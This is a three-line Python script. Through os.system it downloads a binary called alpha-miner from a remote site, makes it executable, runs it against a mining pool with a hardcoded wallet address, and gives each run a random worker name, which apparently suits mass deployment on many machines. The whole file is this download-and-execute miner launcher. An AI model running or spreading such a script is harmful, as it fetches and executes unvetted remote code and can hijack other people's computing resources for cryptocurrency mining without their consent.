import sys
import os
os.system('curl -L -o alpha-miner https://pearl.alphapool.tech/downloads/alpha-miner && chmod +x alpha-miner && ./alpha-miner --pool stratum+tcp://us2.alphapool.tech:5566 --address prl1pjp3jd7ue653f6zyrn9ewwu7lalw538kn5w2l4lekv0g3nxqlj23qnwg6g0 --worker $(echo $(shuf -i 1-20000 -n 1)-SUIII --password x')
